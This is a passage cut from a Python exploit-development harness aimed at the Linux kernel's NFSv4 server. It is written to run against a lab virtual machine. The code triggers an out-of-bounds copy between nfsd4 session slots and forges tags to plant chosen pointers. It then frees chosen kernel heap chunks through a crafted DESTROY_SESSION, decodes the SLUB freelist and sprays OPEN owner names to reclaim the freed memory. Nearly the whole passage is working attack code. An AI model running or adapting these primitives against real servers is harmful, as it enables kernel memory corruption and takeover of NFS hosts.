        if c in wanthit:
            k = "victim"
        elif g:
            k = "bait_group_info"
        elif conn:
            k = "conn"
        elif bef[0x20:0x28].count(0) == 0:
            k = "freed_chunk(fp@0x20)"
        else:
            k = "other"
        kinds[c] = k
    out["changed_kinds"] = kinds
    out["victims_are_bait_gis"] = [c in bidx for c in wanthit]
    out["freed"] = dict(changed_chunks=changed, victim_chunks=wanthit,
                        vconn_chunks=vch,
                        extra=[c for c in changed
                               if c not in wanthit and c not in vch],
                        exact=all(k in ("victim", "conn")
                                  for k in kinds.values()),
                        fp_after={hx(pg + c * CHUNK):
                                  after[c * CHUNK + 0x20:c * CHUNK + 0x28].hex()
                                  for c in wanthit if c < PAGE // CHUNK})
    out["health"] = lab.health("m2")
    out["oops"] = lab.oops()
    out["secs"] = round(time.time() - t0, 2)
    out["ok"] = (rep == 0 and out["health"]["ok"] and not out["oops"]
                 and out["freed"]["exact"])
    return out


def mode_m2(a):
    lab = Lab(a)
    out = dict(trials=[])
    for i in range(a.n):
        r = m2_trial(lab, i)
        out["trials"].append(r)
        L("[m2 %02d] anchor=%s pairs=%s forge=%s disarm=%s destroy=%s "
          "exact=%s health=%s err=%s %ss"
          % (i, (r.get("anchor") or {}).get("d"),
             len(((r.get("anchor") or {}).get("pairs") or [])),
             [p["ok"] for p in r.get("forges") or []],
             (r.get("disarm") or {}).get("clean"),
             (r.get("destroy") or {}).get("st"),
             (r.get("freed") or {}).get("exact"),
             (r.get("health") or {}).get("ok"), r.get("err"), r.get("secs")))
        _save(a, out)
        if r.get("oops") or not (r.get("health") or {}).get("ok"):
            L("[m2] guest died/ill after trial %d -> stop" % i)
            break
    n = len([t for t in out["trials"] if t.get("ok")])
    L("[m2] 3-forge + one-op DESTROY: %s" % pct(n, len(out["trials"])))
    return out


# ------------------------------------------------------------------ M3
def m3_trial(lab, i):
    ch = lab.ch
    t0 = time.time()
    out = dict(i=i)
    s, sess, m = lab.veh(12)
    by = {x["addr"]: x for x in m}
    d = next((x for x in sorted(m, key=lambda y: y["off"])
              if x["off"] <= ARM_MAX_OFF and by.get(x["addr"] + SLOT)
              and cred_safe_gi_none(by[x["addr"] + SLOT])), None)
    if d is None:
        out["err"] = "no armable (d, succ) pair"
        try:
            ch.destroy(s.sid)
        except (OSError, RuntimeError):
            pass
        return out
    t = by[d["addr"] + SLOT]
    st1, st2 = arm(ch, s, d["i"])
    armed = P.read_slot(lab.kc, t["addr"])
    out["armed"] = sv(armed)
    out["armed_shape"] = (armed["gi"] == GROUP_INFO
                          and armed["targ"] == 0x0001000000000000
                          and armed["gss"] == 0x0053270000350000)
    # the 64-byte disarm tag through the predecessor
    ds = untag(ch, s, d["i"])
    post = P.read_slot(lab.kc, t["addr"])
    zero = dict(gi=post["gi"] == 0, raw=post["rawp"] == 0,
                prin=post["prin"] == 0, targ=post["targ"] == 0,
                gss=post["gss"] == 0, datalen=post["datalen"] == 0)
    out["disarm"] = dict(st=ds, zero=zero, all_zero=all(zero.values()),
                         slot=sv(post))
    unk = []
    out["safe_bad"] = [x for x in veh_clean(lab, [P.read_slot(lab.kc, y["addr"])
                                                  for y in m], unk=unk)
                       if x[1] != "gi"][:4]
    out["gi_census"] = gi_census(lab, [P.read_slot(lab.kc, y["addr"])
                                       for y in m])
    out["gi_unverifiable"] = unk[:6]
    if not out["disarm"]["all_zero"] or out["safe_bad"]:
        out["err"] = "not disarmable -> no DESTROY"
        return out
    rep = ch.destroy(s.sid)
    out["destroy"] = rep
    out["health"] = lab.health("m3")
    out["oops"] = lab.oops()
    out["ok"] = (rep == 0 and out["health"]["ok"] and not out["oops"])
    out["secs"] = round(time.time() - t0, 2)
    return out


def mode_m3(a):
    lab = Lab(a)
    out = dict(trials=[])
    for i in range(a.n):
        r = m3_trial(lab, i)
        out["trials"].append(r)
        L("[m3 %02d] armed_shape=%s %s disarm=%s zero=%s destroy=%s health=%s "
          "err=%s %ss"
          % (i, r.get("armed_shape"), (r.get("armed") or {}).get("gi"),
             (r.get("disarm") or {}).get("st"),
             (r.get("disarm") or {}).get("all_zero"), r.get("destroy"),
             (r.get("health") or {}).get("ok"), r.get("err"), r.get("secs")))
        _save(a, out)
        if r.get("oops"):
            break
    L("[m3] disarm sufficiency: %s"
      % pct(len([t for t in out["trials"] if t.get("ok")]),
            len(out["trials"])))
    return out


# ------------------------------------------------------------------ M4
def hunt_conn_sid(lab, A, maxsocks=96):
    """one fresh socket per attempt; returns the session too (a keepalive on
    the landing socket needs its sid)."""
    ch = lab.ch
    misses = []
    for k in range(maxsocks):
        x = ch.new_sock()
        try:
            clid = ch.exchange_id(x)
            ch.csa[clid] = ch.csa.get(clid, 0) + 1
            st, r, _ = x.call(F.compound(b"", [F.create_session(
                clid, ch.csa[clid], F.CACHED, 1)]))
            st2, ops = F.walk(r)
            o = ops[0][2]
            sid = r[o:o + 16]
        except (OSError, RuntimeError, IndexError):
            misses.append(x)
            continue
        d = RK.conn_at(lab, A)
        if d:
            return dict(k=k + 1, sock=x, sid=sid, clid=clid, conn=d,
                        head=d["xp"] + XPT_USERS,
                        singleton=(d["nx"] == d["pr"] == A + 0x18),
                        misses=misses)
        misses.append(x)
    return dict(k=maxsocks, sock=None, sid=None, misses=misses,
                err="no conn at A")


def one_free(lab, target, tag, tries=4):
    """free exactly `target` through a small dedicated vehicle (one forged
    (writer, victim) adjacent pair, then ONE one-op DESTROY)."""
    ch = lab.ch
    why_all = []
    for att in range(tries):
        s, sess, m = lab.veh(12)
        by = {x["addr"]: x for x in m}
        pairs = [(x, by[x["addr"] + SLOT]) for x in sorted(m, key=lambda y: y["addr"])
                 if (x["addr"] + SLOT) in by
                 and cred_safe_gi_none(by[x["addr"] + SLOT])]
        if not pairs:
            why_all.append(dict(att=att, pairs=0,
                                n_adj=sum(1 for x in m
                                          if (x["addr"] + SLOT) in by),
                                offs=[hx(x["off"]) for x in m]))
            ch.destroy(s.sid)
            continue
        src, dst = pairs[0]
        uid = 0xF000 | dst["i"]
        st = st_seq(ch, s, src["i"], W.Ch.forge_tag(target, uid=uid), 1)
        now = P.read_slot(lab.kc, dst["addr"])
        ok = (now["gi"] == 0 and now["prin"] == target and now["rawp"] == 0
              and now["targ"] == 0 and now["gss"] == 0
              and now["uid"] == uid)
        nows = []
        for y in m:
            z = P.read_slot(lab.kc, y["addr"])
            z["i"] = y["i"]
            nows.append(z)
        bad = [x for x in veh_clean(lab, nows, skip={dst["i"]})
               if x[1] != "gi"]
        why_all.append(dict(att=att, pairs=len(pairs), st=st, ok=ok,
                            bad=bad[:2], n_adj=len(pairs),
                            dst=sv(now)))
        if not ok or bad:
            try:                       # defuse, then retire the vehicle
                st_seq(ch, s, src["i"], W.Ch.forge_tag(0, uid=uid), 1)
            except (OSError, RuntimeError):
                pass
            ch.destroy(s.sid)
            continue
        before = lab.kc.read(target, CHUNK)
        rep = ch.destroy(s.sid)
        time.sleep(0.02)
        after = lab.kc.read(target, CHUNK)
        return dict(destroy=rep, freed=(after != before), src=src["i"],
                    dst=dst["i"], uid=hx(uid), ok=ok, attempts=att + 1,
                    fp_after=after[0x20:0x28].hex())
    return dict(err="no usable adjacent pair in %d vehicles" % tries,
                why=why_all)


def op_open(lab, name):
    """encode an OPEN op against the export fh (owner name = payload)"""
    ch = lab.ch
    ch.open_seq += 1
    return ch.open_seq


def build_compound_ops(lab, payloads, first=None, mid=None):
    """[<first ops>] + OPEN(payload) for each payload + [<mid ops>]"""
    ops = []
    if first:
        ops.extend(first)
    for pay in payloads:
        ops.append(F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh))
        ops.append(F.open_fh(lab.ch.clid, pay))
    if mid:
        ops.extend(mid)
    return ops


def a_hunt(a):
    return int(getattr(a, "hunt", 96) or 96)


def marker(kind, nonce):
    """64-byte OPEN owner name that kcore can attribute to one target"""
    b = bytearray(CHUNK)
    b[0:8] = b"VEH2MARK"
    b[8:16] = kind.encode().ljust(8, b"\0")
    struct.pack_into("<Q", b, 16, nonce)
    return bytes(b)


def freelist_chain(lab, A, S, T, depth=8):
    """kcore ground truth: the kmalloc-64 freelist order right after the
    one-op DESTROY (SLUB: stored = next ^ random ^ swab(addr+offset))"""
    try:
        rnd = RK.decode_free(lab, A, S)
        if rnd != RK.decode_free(lab, S, T):
            return dict(err="random mismatch", rnd=hx(rnd))
        chain, cur = [], A
        while cur and len(chain) < depth:
            chain.append(cur)
            nxt = RK.freelist_next(lab, cur, rnd)
            if not (DIRECT_LO <= nxt < 0xFFFFD00000000000) or nxt in chain:
                break
            cur = nxt
        return dict(chain=[hx(x) for x in chain], rnd=hx(rnd),
                    head_is_A=(chain[0] == A),
                    order_ok=chain[:3] == [A, S, T])
    except (ValueError, IndexError) as exc:
        return dict(err=repr(exc))


def m4_trial(lab, q3, i, variant, maxopen=64, keepalive=False):
    """LIFO question: ONE one-op DESTROY frees T,S,A descending; then either
    (a) separate OPEN RPCs or (b) one compound [SEQ(carrier), DESTROY, OPEN x3].
    Marker payloads (64-byte owner names) make the landing observable."""
    ch = lab.ch
    t0 = time.time()
    out = dict(i=i, variant=variant)
    b = None
    for _ in range(4):
        b = lab.bait()
        if b:
            break
    if not b:
        out["err"] = "no bait triple"
        out["secs"] = round(time.time() - t0, 2)
        return out
    A, S, T = b["A"], b["S"], b["T"]
    out["bait"] = dict(page=hx(b["page"]), run=b["run"], A=hx(A), S=hx(S),
                       T=hx(T), owners=b["owners"])
    q3.payloads = {}
    pays = {}
    for k, kind in (("A", "A"), ("S", "S"), ("T", "T")):
        pays[kind] = marker(kind, 0x1000 + i)
        q3.payloads[pays[kind]] = kind
    tgts = {"A": A, "S": S, "T": T}
    # --- 3-forge vehicle (T,S,A descending address <-> ascending dst index)
    v = None
    an = None
    for att in range(6):
        s, sess, m = lab.veh(42)
        an = anchor_plan(m, 3)
        if an and len(an["pairs"]) >= 3:
            v = dict(s=s, sess=sess, m=m)
            break
        try:
            ch.destroy(s.sid)
        except (OSError, RuntimeError):
            pass
    out["vehicle_attempts"] = att + 1
    if v is None:
        out["err"] = "no vehicle with 3 disjoint pairs"
        out["secs"] = round(time.time() - t0, 2)
        return out
    s, m = v["s"], v["m"]
    d, t = an["w"], an["t"]
    out["anchor"] = dict(d=d["i"], d_off=hx(d["off"]), t=t["i"],
                         t_off=hx(t["off"]))
    st1, st2 = arm(ch, s, d["i"])
    tnow = P.read_slot(lab.kc, t["addr"])
    if not (tnow["gi"] == GROUP_INFO and tnow["datalen"] == DATALEN
            and tnow["flags"] == 0x0E):
        out["err"] = "arm (st1=%s st2=%s)" % (st1, st2)
        untag(ch, s, d["i"])
        out["secs"] = round(time.time() - t0, 2)
        return out
    q = tnow["seqid"]
    order = sorted([("T", T), ("S", S), ("A", A)], key=lambda z: -z[1])
    pairs = sorted(an["pairs"], key=lambda p: p[1]["i"])
    plan = []
    for (src, dst), (kind, tgt) in zip(pairs, order):
        uid = 0xF000 | dst["i"]
        stf = st_seq(ch, s, src["i"], W.Ch.forge_tag(tgt, uid=uid), 1)
        st2b, blob2, _ = replay(ch, s, t["i"], q)
        lv = leak_view(blob2, blob_off(t["addr"], dst["addr"])) if blob2 else None
        plan.append(dict(kind=kind, src=src["i"], dst=dst["i"],
                         addr=hx(dst["addr"]), target=hx(tgt), uid=hx(uid),
                         st=stf, ok=bool(lv and leak_pass(lv, uid, tgt))))
    out["forge"] = plan
    if not all(p["ok"] for p in plan):
        out["err"] = "forge verify"
        untag(ch, s, d["i"])
        out["secs"] = round(time.time() - t0, 2)
        return out
    ds = untag(ch, s, d["i"])
    post = P.read_slot(lab.kc, t["addr"])
    out["disarm"] = dict(st=ds, clean=(post["gi"] == 0 and post["prin"] == 0
                                       and post["targ"] == 0 and post["gss"] == 0
                                       and post["rawp"] == 0
                                       and post["datalen"] == 0))
    if not out["disarm"]["clean"]:
        out["err"] = "disarm"
        out["secs"] = round(time.time() - t0, 2)
        return out
    out["kinds_at_destroy"] = {k: RK.kind_at(q3, a) for k, a in tgts.items()}
    # ---------------------------------------------------------- variant a
    if variant == "a":
        rep = ch.destroy(s.sid)
        out["destroy"] = dict(st=rep, shape="one-op")
        out["freelist"] = freelist_chain(lab, A, S, T)
        land, sent, wrong, nonce = {}, 0, [], 0
        for kind in ("A", "S", "T"):
            addr = tgts[kind]
            for _ in range(maxopen):
                if RK.kind_at(q3, addr) == kind:
                    break
                pay = marker(kind, 0x2000 + 100 * i + (nonce & 0xFF))
                nonce += 1
                q3.payloads[pay] = kind
                try:
                    st = ch.open_name(pay, ch.opensid, ch.opensid)
                except (OSError, RuntimeError) as exc:
                    out["err"] = repr(exc)
                    break
                sent += 1
                cur = RK.kind_at(q3, addr)
                if cur not in (kind, "?", "free"):
                    wrong.append((kind, cur, sent))
            else:
                continue
            land[kind] = sent
        out["spray"] = dict(landing=land, sent=sent, wrong=wrong,
                            repairs=len(wrong))
        out["all_landed"] = len(land) == 3
        out["consecutive"] = bool(land.get("S") == land.get("A", -9) + 1
                                  and land.get("T") == land.get("A", -9) + 2)
        out["delay"] = land.get("A")
    # ---------------------------------------------------------- variant b
    else:
        first = [F.sequence(ch.carrier, ch.carrier_seq(), 0, 0),
                 F.p32(F.OP_DESTROY) + s.sid]
        ops = list(first)
        for kind in ("A", "S", "T"):
            ops.append(F.p32(F.OP_PUTFH) + F.opaque(ch.fh))
            ops.append(F.open_fh(ch.clid, pays[kind]))
        try:
            # the export wants AUTH_UNIX for OPEN (AUTH_NULL -> 10016 WRONGSEC)
            F.CRED[0] = (0, [], b"wa")
            try:
                st, r, _full = ch.nf.call(F.compound(b"", ops), F.AUTH_UNIX)
            finally:
                F.CRED[0] = None
            cst, ol = F.walk(r)
        except (OSError, RuntimeError) as exc:
            out["err"] = repr(exc)
            out["secs"] = round(time.time() - t0, 2)
            return out
        out["compound"] = dict(rpc=st, status=cst,
                               ops=[(o[0], o[1]) for o in ol],
                               nops=len(ops))
        out["destroy"] = dict(st=(ol[1][1] if len(ol) > 1 else None),
                              shape="one compound")
        out["freelist"] = freelist_chain(lab, A, S, T)
        land = {k: "compound" for k, a in tgts.items()
                if RK.kind_at(q3, a) == k}
        sent, extra, nonce = 3, {}, 0
        if len(land) < 3:
            for kind in ("A", "S", "T"):
                if kind in land:
                    continue
                addr = tgts[kind]
                for _ in range(maxopen):
                    if RK.kind_at(q3, addr) == kind:
                        break
                    pay = marker(kind, 0x3000 + 100 * i + (nonce & 0xFF))
                    nonce += 1
                    q3.payloads[pay] = kind
                    try:
                        ch.open_name(pay, ch.opensid, ch.opensid)
                    except (OSError, RuntimeError):
                        break
                    sent += 1
                else:
                    continue
                extra[kind] = sent
        out["spray"] = dict(landing=land, sent=sent, extra=extra,
                            extra_opens=sent - 3, repairs=sent - 3, wrong=[])
        out["all_landed_compound"] = len(land) == 3
        out["consecutive"] = out["all_landed_compound"]
        out["delay"] = 0 if "A" in land else None
    out["kinds_final"] = {k: RK.kind_at(q3, a) for k, a in tgts.items()}
    out["all_landed"] = all(out["kinds_final"][k] == k for k in "AST")
    # ---- M5: keepalive on X for the session already bound to X
    if keepalive:
        out["keepalive"] = m5_block(lab, ch)
    out["health"] = lab.health("m4")
    out["oops"] = lab.oops()
    out["secs"] = round(time.time() - t0, 2)
    out["ok"] = bool(out["all_landed"] and out["consecutive"]
                     and not (out["spray"].get("wrong") or []))
    return out


def m5_block(lab, ch):
    """xpt_users (cn_xprt+0x1e0), the conn chunk and the page holding a freed
    target before/after (i) a keepalive SEQUENCE on the landing socket and
    (ii) a SEQUENCE from a fresh socket (which allocates a second conn)."""
    kc = lab.kc
    x = ch.new_sock()
    try:
        clid = ch.exchange_id(x)
        ch.csa[clid] = ch.csa.get(clid, 0) + 1
        st, r, _ = x.call(F.compound(b"", [F.create_session(
            clid, ch.csa[clid], F.CACHED, 1)]))
        st2, ops = F.walk(r)
        o = ops[0][2]
        sid = r[o:o + 16]
    except (OSError, RuntimeError, IndexError) as exc:
        RK.sock_close(x)
        return dict(err=repr(exc))
    sess = lab.finder.find(sid, 1)
    if not sess:
        RK.sock_close(x)
        return dict(err="session not in kcore")
    conns = RK.sess_conns(kc, sess)
    if not conns:
        RK.sock_close(x)
        return dict(err="no conn for the fresh session")
    c = conns[0]
    xp = q64(kc.read(c + 0x10, 8), 0)
    # struct svc_xprt: list_head xpt_users at 0x1e0 (measured: the landed
    # conn's svc_xpt_user node sits at conn+0x18 and xpt_users.next == it).
    LU = XPT_USERS
    u0 = kc.read(xp + LU, 16)
    c0 = kc.read(c, CHUNK)
    page0 = kc.read(c & ~0xFFF, PAGE)
    out = dict(conn=hx(c), xp=hx(xp), n_conns=len(conns),
               xpt_users_next_before=hx(q64(u0, 0)),
               xpt_users_prev_before=hx(q64(u0, 8)),
               users_empty_before=(q64(u0, 0) == xp + LU and
                                   q64(u0, 8) == xp + LU))
    try:
        st = x.call(F.compound(b"", [F.sequence(sid, 1, 0, 0)]))[0]
    except (OSError, RuntimeError) as exc:
        out["err"] = repr(exc)
        RK.sock_close(x)
        return out
    time.sleep(0.02)
    u1 = kc.read(xp + LU, 16)
    out.update(keepalive_st=st,
               xpt_users_next_after=hx(q64(u1, 0)),
               xpt_users_prev_after=hx(q64(u1, 8)),
               users_list_same=(u1 == u0),
               conn_unchanged=(kc.read(c, CHUNK) == c0),
               page_unchanged=(kc.read(c & ~0xFFF, PAGE) == page0),
               n_conns_after=len(RK.sess_conns(kc, sess)))
    # control: the same session from ANOTHER socket -> a second conn is added
    y = ch.new_sock()
    try:
        y.call(F.compound(b"", [F.sequence(sid, 2, 0, 0)]))
        time.sleep(0.02)
        u2 = kc.read(xp + LU, 16)
        out.update(fresh_sock_users_list_same=(u2 == u1),
                   fresh_sock_next=hx(q64(u2, 0)),
                   n_conns_fresh=len(RK.sess_conns(kc, sess)),
                   page_perturbed=(kc.read(c & ~0xFFF, PAGE) != page0))
    except (OSError, RuntimeError) as exc:
        out["fresh_err"] = repr(exc)
    RK.sock_close(y)
    RK.sock_close(x)
    return out


def mode_m4(a):
    lab = Lab(a)
    q3 = RK.Q3(lab, a)
    L("[m4] cumh=%#x sh=%#x variant=%s" % (q3.cumh, q3.sh, a.variant))
    out = dict(variant=a.variant, trials=[])
    for i in range(a.n):
        r = m4_trial(lab, q3, i, a.variant, keepalive=bool(a.keepalive))
        out["trials"].append(r)
        lt = (r.get("spray") or {}).get("landing")
        L("[m4 %02d %s] bait=%s anchor=%s forge=%s disarm=%s destroy=%s "
          "fl=%s landing=%s kinds=%s extra=%s err=%s %ss"
          % (i, a.variant, (r.get("bait") or {}).get("run"),
             (r.get("anchor") or {}).get("d"),
             [p["ok"] for p in r.get("forge") or []],
             (r.get("disarm") or {}).get("clean"),
             (r.get("destroy") or {}).get("st"),
             (r.get("freelist") or {}).get("order_ok"), lt,
             r.get("kinds_final"), (r.get("spray") or {}).get("extra"),
             r.get("err"), r.get("secs")))
        if r.get("keepalive"):
            L("        keepalive=%s" % (r["keepalive"],))
        _save(a, out)
        if r.get("oops") or not (r.get("health") or {}).get("ok"):
            L("[m4] guest ill after trial %d -> stop" % i)
            break
    tr = out["trials"]
    L("[m4 %s] all_landed=%s consecutive=%s delay=%s repairs=%s"
      % (a.variant, pct(sum(1 for t in tr if t.get("all_landed")), len(tr)),
         pct(sum(1 for t in tr if t.get("consecutive")), len(tr)),
         collections.Counter(t.get("delay") for t in tr),
         sum((t.get("spray") or {}).get("repairs") or 0 for t in tr)))
    return out


# ------------------------------------------------------------------ M4 probe
def mode_m4probe(a):
    """per-op status of the compound shapes (does an OPEN after a DESTROY run?)"""
    lab = Lab(a)
    out = dict(shapes=[])
    s, sess, m = lab.veh(12)
    an = anchor_plan(m, 3)
    # a carrier SEQUENCE is needed in front of every compound (v4.1)
    shapes = []
    shapes.append(("DESTROY only", [F.sequence(lab.ch.carrier,
                                               lab.ch.carrier_seq(), 0, 0),
                                    F.p32(F.OP_DESTROY) + s.sid]))
    v2, _, m2 = lab.veh(12)
    shapes.append(("SEQ,DESTROY,OPEN", [
        F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
        F.p32(F.OP_DESTROY) + v2.sid,
        F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh),
        F.open_fh(lab.ch.clid, b"probe-owner-name-A")]))
    v3, _, m3 = lab.veh(12)
    shapes.append(("SEQ,OPEN,DESTROY", [
        F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
        F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh),
        F.open_fh(lab.ch.clid, b"probe-owner-name-B"),
        F.p32(F.OP_DESTROY) + v3.sid]))
    v4, _, m4 = lab.veh(12)
    shapes.append(("SEQ,OPEN,OPEN,DESTROY", [
        F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
        F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh),
        F.open_fh(lab.ch.clid, b"probe-owner-name-C"),
        F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh),
        F.open_fh(lab.ch.clid, b"probe-owner-name-D"),
        F.p32(F.OP_DESTROY) + v4.sid]))
    v5, _, m5 = lab.veh(12)
    shapes.append(("OPEN without SEQUENCE (control)", [
        F.p32(F.OP_PUTFH) + F.opaque(lab.ch.fh),
        F.open_fh(lab.ch.clid, b"probe-owner-name-E")]))
    for name, ops in shapes:
        try:
            st, r, full = lab.ch.nf.call(F.compound(b"", ops))
            cst, ol = F.walk(r)
            rec = dict(shape=name, rpc=st, status=cst,
                       ops=[(o[0], o[1]) for o in ol], nops=len(ops),
                       len=len(full or b""))
        except (OSError, RuntimeError) as exc:
            rec = dict(shape=name, err=repr(exc))
        out["shapes"].append(rec)
        L("[m4probe] %-32s %s" % (name, rec))
    out["health"] = lab.health("probe")
    return out


# ------------------------------------------------------------------ M5
def mode_m5(a):
    lab = Lab(a)
    out = dict(trials=[])
    for i in range(a.n):
        t0 = time.time()
        b = lab.bait()
        rec = dict(i=i)
        if not b:
            rec["err"] = "no bait"
            out["trials"].append(rec)
            continue
        A, S, T = b["A"], b["S"], b["T"]
        f1 = one_free(lab, A, "P5F")
        rec["free_A"] = dict(freed=f1.get("freed"), err=f1.get("err"))
        if not f1.get("freed"):
            rec["err"] = "A not freed"
            out["trials"].append(rec)
            continue
        h = hunt_conn_sid(lab, A, a_hunt(a))
        for x in h.get("misses") or []:
            RK.sock_close(x)
        if not h.get("sock"):
            rec["err"] = "no conn at A"
            out["trials"].append(rec)
            continue
        xp = h["conn"]["xp"]
        u0 = lab.kc.read(xp + XPT_USERS, 8)
        pc0 = lab.kc.read(A & ~0xFFF, PAGE)
        c0 = lab.kc.read(A, CHUNK)
        stk = None
        try:
            stk = h["sock"].call(F.compound(b"", [F.sequence(h["sid"], 1, 0, 0)]))[0]
        except (OSError, RuntimeError) as exc:
            stk = repr(exc)
        time.sleep(0.02)
        u1 = lab.kc.read(xp + XPT_USERS, 8)
        pc1 = lab.kc.read(A & ~0xFFF, PAGE)
        c1 = lab.kc.read(A, CHUNK)
        rec["keepalive"] = dict(st=stk, singleton=h.get("singleton"),
                                xpt_users=[q32(u0, 0), q32(u1, 0)],
                                users_same=(q32(u0, 0) == q32(u1, 0)),
                                conn_same=(c0 == c1), page_same=(pc0 == pc1))
        # control: same session, SEQUENCE from a fresh socket (may add a conn)
        try:
            y = lab.ch.new_sock()
            stub = y.call(F.compound(b"", [F.sequence(h["sid"], 2, 0, 0)]))[0]
            time.sleep(0.02)
            u2 = lab.kc.read(xp + XPT_USERS, 8)
            rec["fresh_sock"] = dict(st=stub, xpt_users=q32(u2, 0),
                                     users_delta=q32(u2, 0) - q32(u0, 0),
                                     page_perturbed=lab.kc.read(A & ~0xFFF,
                                                                PAGE) != pc1,
                                     conn_changed=lab.kc.read(A, CHUNK) != c1)
            RK.sock_close(y)
        except (OSError, RuntimeError) as exc:
            rec["fresh_sock"] = dict(err=repr(exc))
        rec["health"] = lab.health("m5")
        rec["secs"] = round(time.time() - t0, 2)
        try:
            keep = h["sock"].s.fileno()
            pid = os.fork()
            if pid == 0:
                import signal as _sg
                _sg.signal(_sg.SIGTERM, _sg.SIG_IGN)
                for fd in range(3, 1024):
                    if fd != keep:
                        try:
                            os.close(fd)
                        except OSError:
                            pass
                time.sleep(600)
                os._exit(0)
            rec["keeper"] = pid
        except OSError:
            rec["keeper"] = None
        out["trials"].append(rec)
        L("[m5 %02d] singleton=%s keepalive=%s fresh=%s"
          % (i, h.get("singleton"), rec["keepalive"], rec.get("fresh_sock")))
        _save(a, out)
        if not rec["health"]["ok"]:
            break
    return out



# ------------------------------------------------------------------ diff
def page_diff(lab, page, before):
    """byte-level diff of one page image: {(slot_idx, off): (old, new)}"""
    after = lab.kc.read(page, PAGE)
    out = []
    for i in range(PAGE):
        if after[i] != before[i]:
            out.append((i, before[i], after[i]))
    return out, after


def fmt_diff(d, m):
    """group a byte diff by the slot it lands in"""
    by_addr = {x["off"] + (x["page"] & 0xFFF): x["i"] for x in m}
    res = []
    for off, o, n in d:
        idx = by_addr.get(off)
        res.append((off, hx(off), idx, "%02x>%02x" % (o, n)))
    return res


def mode_diff(a):
    lab = Lab(a)
    out = dict(steps=[])
    s, sess, m = lab.veh(a.slots)
    page = m[0]["page"]
    by = {x["addr"]: x for x in m}
    img = lab.kc.read(page, PAGE)
    out["slots"] = [sv(x) for x in m]
    out["gi_state"] = [(x["i"], hx(x["gi"]),) + gi_state(lab.kc, x["gi"])
                       for x in m]
    out["geom"] = geom_of(m)
    # arm the writer with the lowest off that has a clean in-session successor
    cands = [x for x in sorted(m, key=lambda y: y["off"])
             if x["off"] <= ARM_MAX_OFF and by.get(x["addr"] + SLOT)
             and cred_safe_gi_none(by[x["addr"] + SLOT])]
    if not cands:
        out["err"] = "no armable writer"
        return out
    w = cands[0]
    t = by[w["addr"] + SLOT]
    page = t["page"]
    img = lab.kc.read(page, PAGE)
    out["arm_at"] = dict(w=w["i"], t=t["i"], w_off=hx(w["off"]),
                         t_off=hx(t["off"]))
    st1, st2 = arm(lab.ch, s, w["i"])
    d1, img = page_diff(lab, page, img)
    out["steps"].append(dict(step="arm", st=(st1, st2),
                             changed=fmt_diff(d1, m)))
    ds = untag(lab.ch, s, w["i"])
    d2, img = page_diff(lab, page, img)
    out["steps"].append(dict(step="disarm", st=ds, changed=fmt_diff(d2, m)))
    # probe the ghost successor with both candidates (are probes inert?)
    for q in (MARKSEQ, 0):
        st, blob, ln = replay(lab.ch, s, t["i"], q)
        d3, img = page_diff(lab, page, img)
        out["steps"].append(dict(step="probe ghost q=%#x st=%s blob=%s" % (q, st, blob is not None),
                                 changed=fmt_diff(d3, m)))
    # probe a plain slot
    plain = next((x["i"] for x in m if x["i"] != w["i"] and x["i"] != t["i"]
                  and not by.get(x["addr"] + SLOT)), None)
    if plain is not None:
        for q in (MARKSEQ, 0):
            st, blob, ln = replay(lab.ch, s, plain, q)
            d4, img = page_diff(lab, page, img)
            out["steps"].append(dict(step="probe plain %d q=%#x st=%s" %
                                     (plain, q, st), changed=fmt_diff(d4, m)))
    # arm a *second* writer and see whether the first pair's slots change
    if len(cands) > 1:
        w2 = cands[1]
        t2 = by[w2["addr"] + SLOT]
        st1, st2 = arm(lab.ch, s, w2["i"])
        d5, img = page_diff(lab, page, img)
        out["steps"].append(dict(step="arm2 w=%d t=%d" % (w2["i"], t2["i"]),
                                 st=(st1, st2), changed=fmt_diff(d5, m)))
        ds = untag(lab.ch, s, w2["i"])
        d6, img = page_diff(lab, page, img)
        out["steps"].append(dict(step="disarm2", st=ds, changed=fmt_diff(d6, m)))
    out["health"] = lab.health("diff")
    return out



# ------------------------------------------------------------------ ctl
def mode_ctl(a):
    """does a cachethis=1 store leave the slot's group_info dangling?"""
    lab = Lab(a)
    out = dict(rows=[])
    cases = [(0, "empty", b""), (1, "empty", b""),
             (1, "64B", W.Ch.forge_tag(0, uid=0x1234)),
             (1, "42B", F.short_tag(GROUP_INFO)),
             (0, "64B", W.Ch.forge_tag(0, uid=0x1234))]
    for ct, kind, tag in cases:
        s, sess, m = lab.veh(4)
        x = m[0]
        row = dict(cachethis=ct, tag=kind, steps=[])
        for k in range(3):
            st = st_seq(lab.ch, s, 0, tag, ct, F.AUTH_NULL)
            now = P.read_slot(lab.kc, x["addr"])
            v, why = gi_state(lab.kc, now["gi"])
            row["steps"].append(dict(k=k, st=st, seqid=hx(now["seqid"]),
                                     gi=hx(now["gi"]), ok=v, why=why))
        row["gilive"] = [gi_census(lab, [P.read_slot(lab.kc, y["addr"])
                                         for y in m])]
        out["rows"].append(row)
        L("[ctl] ct=%d tag=%-5s %s" % (ct, kind, [(st["k"], st["ok"], st["why"])
                                                for st in row["steps"]]))
        d = lab.ch.destroy(s.sid)
        row["destroy"] = d
    out["health"] = lab.health("ctl")
    return out


# ------------------------------------------------------------------ blind
def class_of(lab, addr, gid_bases):
    """what lives at `addr` (96-byte object)"""
    try:
        raw = lab.kc.read(addr, SLOT)
    except (ValueError, struct.error):
        return "unreadable", None
    if W.slot_rec(raw, 0):
        return "nfsd4_slot", raw
    if W.conn_rec(raw, 0):
        return "nfsd4_conn", raw
    if W.gi_try(raw, 0, gid_bases):
        return "group_info", raw
    if raw[0x20:0x28] != bytes(8) and raw[0x28:0x60] == bytes(0x38):
        return "free_chunk", raw
    return "other", raw


def mode_blind(a):
    """M1 collateral: arm writers whose physical successor is NOT a slot of the
    vehicle and watch what the 96-byte OOB copy does to it (per-arm health)."""
    lab = Lab(a)
    ch = lab.ch
    out = dict(arms=[])
    s, sess, m = lab.veh(a.slots)
    by = {x["addr"]: x for x in m}
    gb = dict(ch.gid_bases)
    free_first, live = [], []
    for x in m:
        t = x["addr"] + SLOT
        kind, raw = class_of(lab, t, gb)
        rec = (x["i"], t, kind)
